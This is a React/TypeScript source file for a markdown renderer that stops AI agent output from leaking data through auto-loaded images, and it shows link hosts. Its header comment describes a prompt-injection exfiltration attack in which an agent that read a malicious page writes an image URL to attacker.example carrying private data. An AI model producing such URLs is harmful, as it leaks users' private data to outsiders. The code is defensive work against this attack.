/**
 * SafeMarkdown — renders agent output without letting it leak data.
 *
 * An agent that read a malicious page can be tricked into writing an image
 * like `![](https://attacker.example/?q=<private data>)`. A normal markdown
 * renderer would load it the moment it appears, sending the data out with no
 * click (the "EchoLeak" attack). So:
 *
 * - images are never loaded; they show as a labelled link the user can choose
 *   to open;
 * - links open in a new tab with `noopener noreferrer nofollow`, and show
 *   their real host so a misleading link text can't hide where it goes;
 * - only http(s) and mailto links are clickable (react-markdown already drops
 *   `javascript:` URLs).
 */

import React from 'react';
import ReactMarkdown from 'react-markdown';
import remarkGfm from 'remark-gfm';

function hostOf(href?: string): string | null {
  if (!href) return null;
  try {
    const url = new URL(href);
    return url.protocol === 'mailto:' ? null : url.host;
  } catch {
    return null;
  }
}

function isSafeHref(href?: string): boolean {
  return !!href && /^(https?:|mailto:)/i.test(href);
}

type Renderer = (props: { src?: unknown; alt?: string; href?: string; children?: React.ReactNode }) => React.ReactElement;

/** Element renderers, exported for tests (react-markdown is mocked in jest). */
export const safeComponents: { img: Renderer; a: Renderer } = {
  img: ({ src, alt }) => {
    const href = typeof src === 'string' ? src : undefined;
    const label = alt ? `Image: ${alt}` : 'Image';
    if (!isSafeHref(href)) return <span>[{label}]</span>;
    return (
      <a
        href={href}
        target="_blank"
        rel="noopener noreferrer nofollow"
        title={`Not loaded automatically. Opens ${hostOf(href) ?? href}`}
      >
        [{label}]
      </a>
    );
  },
  a: ({ href, children }) => {
    if (!isSafeHref(href)) return <span>{children}</span>;
    const host = hostOf(href);
    return (
      <a href={href} target="_blank" rel="noopener noreferrer nofollow" title={href}>
        {children}
        {host && (
          <span className="ml-1 text-[0.75em] text-gray-500 dark:text-gray-400 no-underline">
            ({host})
          </span>
        )}
      </a>
    );
  },
};

const SafeMarkdown: React.FC<{ children: string }> = ({ children }) => (
  <ReactMarkdown remarkPlugins={[remarkGfm]} components={safeComponents as any}>
    {children}
  </ReactMarkdown>
);

export default SafeMarkdown;
